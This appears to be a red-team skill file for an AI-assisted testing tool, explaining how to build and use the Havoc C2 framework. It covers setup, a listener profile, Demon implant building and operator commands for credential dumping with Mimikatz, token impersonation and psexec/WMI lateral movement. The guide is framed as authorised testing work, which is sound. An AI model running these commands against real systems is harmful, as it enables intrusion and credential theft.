---
name: Havoc C2 setup and use
description: Covers installing the Havoc team server, building a Demon agent and running common commands. Use when an authorized red team uses Havoc.
category: Post-exploitation
keywords: [command and control]
roe_tier: operator-go
version: "1.0.0"
---

> Ported from Decepticon v2.2.2 (BitterSecurity, Apache-2.0) and modified for Oddjob. See LICENSE-THIRD-PARTY. Commands here are run by the operator from an authorised testing host: Ghosts run only their own task kinds. Record results in Oddjob (add_finding, add_logbook_entry). Stay inside scope and the rules of engagement.

# Havoc C2 setup and use

## Setup

```bash
# Build from source (Linux)
git clone https://github.com/HavocFramework/Havoc
cd Havoc
make ts-build
make client-build
make server-build

# Or run via Docker
docker compose up -d
```

## Architecture

```
   ┌────────────┐       ┌─────────────┐       ┌──────────┐
   │ Operator   │ <───> │ Teamserver  │ <───> │ Demon    │
   │ (Client)   │  TS   │ (Go + gRPC) │  HTTP │ (Implant)│
   └────────────┘       └─────────────┘       └──────────┘
```

- **Teamserver**: Listens on operator port (40056 default) for clients; HTTP listener for demons.
- **Client**: Qt-based desktop UI (Material Dark).

## Configure a profile

```hcl
Teamserver {
  Host = "0.0.0.0"
  Port = 40056
  Build {
    Compiler64 = "data/x86_64-w64-mingw32-cross/bin/x86_64-w64-mingw32-gcc"
    Compiler86 = "data/i686-w64-mingw32-cross/bin/i686-w64-mingw32-gcc"
    Nasm = "/usr/bin/nasm"
  }
}

Operators {
  user "op-alice" { Password = "strongpassword" }
}

Listeners {
  Http {
    Name      = "primary-http"
    Hosts     = ["op-server.com"]
    HostBind  = "0.0.0.0"
    PortBind  = 443
    PortConn  = 443
    Secure    = true
    HostRotation = "round-robin"
    Headers   = ["X-Forwarded-For: 1.2.3.4"]
    UserAgent = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36"
  }
}
```

Then `./havoc server --profile profiles.yaotl -v`.

## Build a Demon

In the client UI:
1. Attack → Payload → Demon
2. Listener: select your HTTP listener
3. Arch: x64 / x86
4. Format: Windows Exe / Windows DLL / Shellcode
5. Sleep Technique: **Ekko** (queue user APC ROP chain) / **Zilean** (timer-based) / **FOLIAGE** (ROP-based)
7. Save → drop on target

```bash
# CLI build (haven't found stable CLI build API as of 2024; use the Qt client for now)
```

## Common commands

```
> shell whoami /all
> proc list
> proc kill <pid>
> token impersonate <pid>
> dotnet inline-execute <SharpHound.exe> -c All
> mimi !sekurlsa::logonpasswords          # built-in Mimikatz wrap
> spawnas <user> <pass> <listener>         # spawn new demon as different user
> jump <psexec64|wmi|smb_lateral> <host>   # lateral movement
```

## Comparison: Havoc vs Sliver vs Mythic vs Cobalt Strike

| | Havoc | Sliver | Mythic | Cobalt Strike |
|---|---|---|---|---|
| **Modern UI** | Yes (Qt MaterialUI) | Web + CLI | Web | Heavy Java |
| **Cross-platform implant** | Windows only (Demon) | Yes (Sliver) | Per-agent (Poseidon=macOS/Linux) | Yes (Beacon) |
| **License** | GPL OSS | GPL OSS | BSD OSS | Commercial $ |

## When to pick Havoc

- Cobalt Strike's price/license unavailable
- Operator team comfortable with Qt UI vs web

When NOT to pick:
- Need cross-platform implant (Sliver/Mythic Poseidon better)
- Need a polished commercial UI for client-deliverable screenshots (CS still wins)

## References

- Havoc Framework docs — havocframework.com
- C5pider's blog — c5pider.com (Ekko, Zilean writeups)
